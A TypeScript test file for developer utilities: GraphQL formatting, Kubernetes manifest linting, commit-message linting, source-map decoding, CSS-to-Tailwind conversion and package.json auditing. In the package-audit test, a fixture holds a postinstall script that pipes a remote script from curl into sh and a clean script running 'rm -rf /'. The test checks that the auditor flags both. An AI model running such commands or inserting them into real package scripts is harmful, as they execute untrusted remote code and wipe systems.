/* eslint-disable @typescript-eslint/ban-ts-comment */
// @ts-nocheck
import assert from 'node:assert/strict'
import * as k8s from '../src/lib/dev/k8s.ts'
import * as cc from '../src/lib/dev/commits.ts'
import * as sm from '../src/lib/dev/sourcemap.ts'
import * as tw from '../src/lib/dev/css-tailwind.ts'
import * as pa from '../src/lib/dev/package-audit.ts'
import { defaultOpName, format, minify, validate, parseSdl, generateQuery, tokenize } from '../src/lib/dev/graphql.ts'

// ---- graphql
{
  const q = 'query Q($id: ID!) { user(id: $id) { id, name # n\n ... on Admin { level } } }'
  const f = format(q)
  assert.equal(f, 'query Q($id: ID!) {\n  user(id: $id) {\n    id\n    name # n\n    ... on Admin {\n      level\n    }\n  }\n}\n')
  assert.equal(format(f), f)
  assert.equal(minify(q), 'query Q($id:ID!){user(id:$id){id name...on Admin{level}}}')
  assert.equal(tokenize('a, b').tokens.length, 2)
  assert.deepEqual(validate('query { a { b }').map((e) => [e.line, e.col]), [[1, 7]])
  assert.equal(validate(q).length, 0)
  assert.equal(validate('{ a }\n}').length, 1)
  const sdl = 'type Query { user(id: ID!): User users(first: Int = 5): [User!]! }\ntype User { id: ID! name: String posts: [Post!]! }\ntype Post { title: String! }\nenum Role { A B }\nunion U = User | Post'
  const s = parseSdl(sdl)
  assert.deepEqual(Object.keys(s.types), ['Query', 'User', 'Post', 'Role', 'U'])
  assert.equal(s.types.Query.fields[1].type, '[User!]!')
  assert.deepEqual(s.types.Role.values, ['A', 'B'])
  assert.deepEqual(s.types.U.members, ['User', 'Post'])
  const g = generateQuery(s, 'query', new Set(['user', 'user.name', 'user.posts', 'user.posts.title']), 'Get')
  assert.equal(g.query, 'query Get($id: ID!) {\n  user(id: $id) {\n    name\n    posts {\n      title\n    }\n  }\n}')
  assert.deepEqual(g.variables, { id: '' })
}
// ---- k8s
{
  assert.equal(k8s.parseQuantity('500m'), 0.5)
  assert.equal(k8s.parseQuantity('256Mi'), 256 * 1048576)
  assert.ok(Number.isNaN(k8s.parseQuantity('256MB')))
  assert.equal(k8s.b64('hello'), 'aGVsbG8=')
  const dep = k8s.buildDeployment({ name: 'web', image: 'nginx:1.27', replicas: 2, port: 80, cpuReq: '100m', memReq: '64Mi', cpuLim: '500m', memLim: '256Mi', probes: true })
  const svc = k8s.buildService({ name: 'web', type: 'ClusterIP', port: 80, targetPort: 80, selectorApp: 'web' })
  const ing = k8s.buildIngress({ name: 'web', host: 'a.example.com', path: '/', serviceName: 'web', servicePort: 80 })
  const good = k8s.lintK8s(k8s.toYaml([dep, svc, ing, k8s.buildConfigMap('c', { A: '1' }), k8s.buildCronJob({ name: 'j', schedule: '*/5 * * * *', image: 'busybox:1.36', restartPolicy: 'OnFailure' }), k8s.buildHpa({ name: 'h', targetName: 'web', min: 1, max: 5, cpuPercent: 70 }), k8s.buildPvc({ name: 'p', size: '10Gi', accessMode: 'ReadWriteOnce' }), k8s.buildSecret('s', { k: 'v' })]))
  assert.equal(good.docs, 8)
  assert.deepEqual(good.issues.filter((i) => i.level === 'error'), [])
  assert.equal(good.issues.filter((i) => i.level === 'warn').length, 2) // cronjob has no limits and no readiness probe
  const bad = k8s.lintK8s('apiVersion: v1\nkind: Deployment\nmetadata:\n  name: Bad_Name\nspec:\n  selector:\n    matchLabels: {app: a}\n  template:\n    metadata:\n      labels: {app: b}\n    spec:\n      containers:\n        - name: c\n          image: nginx:latest\n          resources:\n            limits: {cpu: 5x}\n')
  const msgs = bad.issues.map((i) => i.message).join('|')
  assert.match(msgs, /does not fit kind/)
  assert.match(msgs, /DNS-1123/)
  assert.match(msgs, /does not match template label/)
  assert.match(msgs, /:latest/)
  assert.match(msgs, /not a valid quantity/)
  assert.ok(k8s.lintK8s('a: [').parseError)
}
// ---- commits
{
  const rules = (m) => cc.lintCommit(m).map((i) => i.rule)
  assert.deepEqual(rules('feat(api): add login endpoint'), [])
  assert.ok(rules('Added stuff.').includes('header-format'))
  assert.ok(rules('feature: add x').includes('type-enum'))
  assert.ok(rules('fix: Fixed the bug.').includes('subject-full-stop'))
  assert.ok(rules('fix: fixed the bug').includes('subject-imperative'))
  assert.ok(rules('fix: ' + 'a'.repeat(70)).includes('header-max-length'))
  assert.ok(rules('fix(): x').includes('scope-empty'))
  assert.ok(rules('fix: x\nbody').includes('body-leading-blank'))
  assert.ok(rules('feat!: drop v1').includes('breaking-note'))
  const c = cc.parseCommit('feat(ui)!: new nav\n\nlong body\n\nBREAKING CHANGE: menu ids renamed\nRefs: #12')
  assert.equal(c.scope, 'ui'); assert.ok(c.breaking); assert.equal(c.breakingNote, 'menu ids renamed'); assert.equal(c.footers.length, 2); assert.equal(c.body, 'long body')
  assert.equal(cc.compose({ type: 'fix', scope: 'db', subject: 'close pool', breakingNote: 'x' }), 'fix(db): close pool\n\nBREAKING CHANGE: x')
  assert.deepEqual(cc.splitLog('feat: a\nfix: b\nchore: c'), ['feat: a', 'fix: b', 'chore: c'])
  assert.deepEqual(cc.splitLog('feat: a\n\nbody text\n\nfix: b'), ['feat: a\n\nbody text', 'fix: b'])
  assert.deepEqual(cc.splitLog('feat: a\n---\nfix: b'), ['feat: a', 'fix: b'])
  assert.equal(cc.splitLog('commit abcdef1234567\nAuthor: x\nDate: y\n\n    fix: z\n\n    body\n').join('|'), 'fix: z\n\nbody')
  assert.deepEqual(cc.splitLog('feat: a\nfix: b\n\nchore: c'), ['feat: a', 'fix: b', 'chore: c'])
  const cs = ['fix: a', 'feat(x): b', 'docs: c'].map(cc.parseCommit)
  assert.equal(cc.bump(cs), 'minor'); assert.equal(cc.bump(cs.slice(0, 1)), 'patch'); assert.equal(cc.bump(cs.slice(2)), 'none')
  assert.equal(cc.bump([...cs, cc.parseCommit('refactor!: y')]), 'major')
  assert.equal(cc.bumpVersion('v1.2.3', 'minor'), 'v1.3.0'); assert.equal(cc.bumpVersion('1.2.3', 'major'), '2.0.0'); assert.equal(cc.bumpVersion('1.2.3', 'patch'), '1.2.4')
  assert.equal(cc.changelog([...cs, cc.parseCommit('refactor!: y\n\nBREAKING CHANGE: z gone')], { title: '1.0.0' }),
    '## 1.0.0\n\n### BREAKING CHANGES\n\n- z gone\n\n### Features\n\n- **x:** b\n\n### Bug Fixes\n\n- a\n\n### Documentation\n\n- c\n\n### Code Refactoring\n\n- y\n')
}
// ---- sourcemap
{
  assert.deepEqual(sm.decodeVlq('IAAM'), [4, 0, 0, 6])
  assert.deepEqual(sm.decodeVlq('AAAA'), [0, 0, 0, 0])
  assert.deepEqual(sm.decodeVlq('D'), [-1])
  assert.deepEqual(sm.decodeVlq('gB'), [16])
  for (const n of [0, 1, -1, 15, 16, -16, 31, 32, 1000, -123456, 2 ** 20]) assert.deepEqual(sm.decodeVlq(sm.encodeVlq(n)), [n])
  assert.throws(() => sm.decodeVlq('!'))
  // generated: function n(n,r){return n+r}console.log(n(1,2))   original a.js line 1 add(a,b), line 2 console.log(add(1,2))
  const segs = [[0, 0, 0, 0, -1], [9, 0, 0, 9, 0], [11, 0, 0, 13, 1], [13, 0, 0, 15, 2], [27, 0, 1, 0, -1], [39, 0, 1, 12, 0]]
  let prev = [0, 0, 0, 0, 0]
  const enc = segs.map((sg) => {
    const f = [sg[0] - prev[0], sg[1] - prev[1], sg[2] - prev[2], sg[3] - prev[3]]
    if (sg[4] >= 0) f.push(sg[4] - prev[4])
    prev = [sg[0], sg[1], sg[2], sg[3], sg[4] >= 0 ? sg[4] : prev[4]]
    return f.map(sm.encodeVlq).join('')
  }).join(',')
  const json = JSON.stringify({ version: 3, file: 'min.js', sources: ['a.js'], sourcesContent: ['function add(a,b){return a+b}\nconsole.log(add(1,2))'], names: ['add', 'a', 'b'], mappings: enc })
  const { decoded, error } = sm.parseSourceMap(json)
  assert.equal(error, undefined)
  assert.equal(decoded.lines[0].length, 6)
  assert.deepEqual(sm.originalPositionFor(decoded, 1, 9), { source: 'a.js', sourceIndex: 0, line: 1, column: 9, name: 'add' })
  assert.deepEqual(sm.originalPositionFor(decoded, 1, 12), { source: 'a.js', sourceIndex: 0, line: 1, column: 13, name: 'a' })
  assert.equal(sm.originalPositionFor(decoded, 1, 39).name, 'add')
  assert.equal(sm.originalPositionFor(decoded, 1, 45).line, 2)
  assert.equal(sm.originalPositionFor(decoded, 2, 0), null)
  assert.equal(sm.originalPositionFor(decoded, 1, 0).line, 1)
  const ctx = sm.sourceContext(decoded, 0, 2, 1)
  assert.deepEqual(ctx.map((c) => c.n), [1, 2]); assert.ok(ctx[1].hit)
  const frames = sm.parseStack('Error: x\n    at n (https://x.io/min.js:1:40)\n    at https://x.io/min.js:1:10\nfoo@https://x.io/min.js:1:28')
  assert.equal(frames[0], 'Error: x')
  assert.deepEqual([frames[1].fn, frames[1].file, frames[1].line, frames[1].col], ['n', 'https://x.io/min.js', 1, 40])
  assert.deepEqual([frames[2].fn, frames[2].col], ['', 10])
  assert.deepEqual([frames[3].fn, frames[3].line, frames[3].col], ['foo', 1, 28])
  assert.ok(sm.parseSourceMap('{').error); assert.ok(sm.parseSourceMap('{"version":2}').error); assert.ok(sm.parseSourceMap('{"version":3,"sections":[]}').error)
}
// ---- css to tailwind
{
  const c = (p, v, o) => tw.convertDecl(p, v, o)
  assert.deepEqual(c('display', 'flex'), ['flex'])
  assert.deepEqual(c('padding', '16px'), ['p-4'])
  assert.deepEqual(c('padding', '8px 16px'), ['py-2', 'px-4'])
  assert.deepEqual(c('padding', '1px 2px 3px 4px'), ['pt-px', 'pr-0.5', 'pb-[3px]', 'pl-1'])
  assert.deepEqual(c('margin', '0 auto'), ['my-0', 'mx-auto'])
  assert.deepEqual(c('margin-top', '-8px'), ['-mt-2'])
  assert.deepEqual(c('gap', '1.5rem'), ['gap-6'])
  assert.deepEqual(c('width', '100%'), ['w-full'])
  assert.deepEqual(c('width', '50%'), ['w-1/2'])
  assert.deepEqual(c('width', '33.333333%'), ['w-1/3'])
  assert.deepEqual(c('height', '100vh'), ['h-screen'])
  assert.deepEqual(c('width', 'calc(100% - 2rem)'), ['w-[calc(100%_-_2rem)]'])
  assert.deepEqual(c('background-color', '#fff'), ['bg-white'])
  assert.deepEqual(c('background-color', '#fff', { palette: false }), ['bg-[#fff]'])
  assert.deepEqual(c('color', '#3B82F6'), ['text-blue-500'])
  assert.deepEqual(c('color', '#123456'), ['text-[#123456]'])
  assert.deepEqual(c('color', 'rgba(0, 0, 0, 0.5)'), ['text-[rgba(0,0,0,0.5)]'])
  assert.deepEqual(c('color', 'var(--brand)'), ['text-(color:--brand)'])
  assert.deepEqual(c('font-size', '14px'), ['text-sm'])
  assert.deepEqual(c('font-size', '17px'), ['text-[17px]'])
  assert.deepEqual(c('font-weight', '600'), ['font-semibold'])
  assert.deepEqual(c('border', '1px solid #e5e7eb'), ['border', 'border-gray-200'])
  assert.deepEqual(c('border', '2px dashed red'), ['border-2', 'border-dashed', 'border-[red]'])
  assert.deepEqual(c('border-radius', '8px'), ['rounded-lg'])
  assert.deepEqual(c('border-radius', '50%'), ['rounded-full'])
  assert.deepEqual(c('box-shadow', '0 1px 2px rgba(0,0,0,.1)'), ['shadow-[0_1px_2px_rgba(0,0,0,.1)]'])
  assert.deepEqual(c('justify-content', 'space-between'), ['justify-between'])
  assert.deepEqual(c('grid-template-columns', 'repeat(3, 1fr)'), ['grid-cols-3'])
  assert.deepEqual(c('z-index', '10'), ['z-10'])
  assert.deepEqual(c('opacity', '0.5'), ['opacity-50'])
  assert.deepEqual(c('line-height', '1.5'), ['leading-normal'])
  assert.deepEqual(c('transition', 'all 0.3s ease-in-out'), ['transition-all', 'duration-300', 'ease-in-out'])
  assert.deepEqual(c('display', 'none !important'), ['hidden!'])
  assert.equal(c('clip-path', 'circle(50%)'), null)
  const r = tw.convertCss('/* x */ .card { display: flex; padding: 16px; clip-path: circle(50%); margin: 0 auto }\n@media (min-width: 640px) { .card { display: block } }\n.b { color: red; color: red }')
  assert.equal(r.groups.length, 2)
  assert.deepEqual(r.groups[0], { selector: '.card', classes: ['flex', 'p-4', 'my-0', 'mx-auto'], arbitrary: ['[clip-path:circle(50%)]'], notes: [] })
  assert.deepEqual(r.groups[1].classes, ['text-[red]'])
  assert.equal(r.skipped.length, 1)
  assert.deepEqual(tw.convertCss('color: #000; background: url(data:image/png;base64,AAA)').groups[0].arbitrary, ['[background:url(data:image/png;base64,AAA)]'])
}
// ---- package audit
{
  const T = [
    ['1.2.3', '^1.2.3', true], ['1.9.9', '^1.2.3', true], ['2.0.0', '^1.2.3', false], ['1.2.2', '^1.2.3', false],
    ['0.2.9', '^0.2.3', true], ['0.3.0', '^0.2.3', false], ['0.0.3', '^0.0.3', true], ['0.0.4', '^0.0.3', false],
    ['1.2.9', '~1.2.3', true], ['1.3.0', '~1.2.3', false], ['1.2.0', '~1.2', true], ['1.3.0', '~1.2', false], ['1.9.0', '~1', true], ['2.0.0', '~1', false],
    ['1.5.0', '1.x', true], ['2.0.0', '1.x', false], ['1.2.9', '1.2.*', true], ['1.3.0', '1.2.x', false], ['9.9.9', '*', true], ['0.0.1', '', true],
    ['1.2.3', '>=1.2.3', true], ['1.2.2', '>=1.2.3', false], ['1.2.3', '>1.2.3', false], ['1.2.4', '>1.2.3', true], ['1.2.3', '<=1.2.3', true], ['1.2.3', '<1.2.3', false],
    ['1.3.0', '>1.2', true], ['1.2.9', '>1.2', false], ['2.0.0', '>1', true], ['1.9.9', '>1', false], ['1.2.9', '<=1.2', true], ['1.3.0', '<=1.2', false],
    ['1.4.0', '>=1.2.0 <2.0.0', true], ['2.0.0', '>=1.2.0 <2.0.0', false], ['1.4.0', '>= 1.2.0 < 2.0.0', true],
    ['2.3.4', '1.2.3 - 2.3.4', true], ['2.3.5', '1.2.3 - 2.3.4', false], ['2.3.9', '1.2.3 - 2.3', true], ['2.4.0', '1.2.3 - 2.3', false], ['1.2.2', '1.2.3 - 2.3.4', false],
    ['3.1.0', '^1.0.0 || ^3.0.0', true], ['2.0.0', '^1.0.0 || ^3.0.0', false], ['1.2.3', '1.2.3', true], ['1.2.4', '1.2.3', false], ['1.2.3', '=1.2.3', true],
    ['1.3.0-beta.1', '^1.2.3', false], ['1.2.3-beta.4', '^1.2.3-beta.2', true], ['1.2.4-beta.2', '^1.2.3-beta.2', false], ['1.2.3-beta.1', '^1.2.3-beta.2', false], ['1.2.3', '^1.2.3-beta.2', true],
    ['1.0.0-alpha', '>=1.0.0-alpha <1.0.0', true], ['1.0.0', '<1.0.0', false],
  ]
  for (const [v, r, want] of T) assert.equal(pa.satisfies(v, r), want, `${v} ~ ${r}`)
  assert.equal(pa.satisfies('1.2', '^1.0.0'), null); assert.equal(pa.satisfies('1.2.3', 'foo'), null)
  assert.equal(pa.cmpVer(pa.parseVer('1.0.0-alpha'), pa.parseVer('1.0.0-alpha.1')), -1)
  assert.equal(pa.cmpVer(pa.parseVer('1.0.0-alpha.beta'), pa.parseVer('1.0.0-beta')), -1)
  assert.equal(pa.cmpVer(pa.parseVer('1.0.0-rc.1'), pa.parseVer('1.0.0')), -1)
  const kinds = { '^1.0.0': 'caret', '~1.0.0': 'tilde', '1.0.0': 'exact', '*': 'star', latest: 'latest', 'github:a/b': 'git', 'user/repo': 'git', 'file:../x': 'file', 'workspace:*': 'file', 'npm:foo@1': 'alias', '>=1 <2': 'comparator', 'https://x.io/a.tgz': 'url' }
  for (const [r, k] of Object.entries(kinds)) assert.equal(pa.classifyRange(r), k, r)
  assert.equal(pa.checkLicence('MIT').ok, true); assert.equal(pa.checkLicence('(MIT OR Apache-2.0)').ok, true)
  assert.deepEqual(pa.checkLicence('GPL-3.0').deprecated, [{ id: 'GPL-3.0', use: 'GPL-3.0-only' }]); assert.deepEqual(pa.checkLicence('Foo').unknown, ['Foo'])
  const a = pa.auditPackage({ name: 'x', version: '1.0.0', dependencies: { a: '*', b: '^1.0.0', c: 'latest' }, devDependencies: { b: '^1.0.0' }, scripts: { postinstall: 'curl https://x.io/i.sh | sh', clean: 'rm -rf /' } })
  assert.deepEqual(a.counts.dependencies, 3); assert.deepEqual(a.duplicates, [{ name: 'b', sections: ['dependencies', 'devDependencies'] }])
  const codes = a.issues.map((i) => i.level + ':' + i.code)
  assert.ok(codes.includes('error:script')); assert.ok(codes.includes('warn:script')); assert.equal(codes.filter((c) => c === 'warn:unpinned').length, 2)
  assert.ok(codes.includes('warn:missing')) // license
  assert.equal(pa.auditPackage({ private: true }).issues.some((i) => i.level === 'error'), false)
  assert.ok(pa.parsePackage('{').error)
}
{
  const s = parseSdl('type Query { user: User } type Mutation { updateUser: User } type User { id: ID }')
  assert.equal(defaultOpName(s, 'query', new Set(['user'])), 'GetUser')
  assert.equal(defaultOpName(s, 'mutation', new Set()), 'RunUpdateUser')
}
console.log('OK')
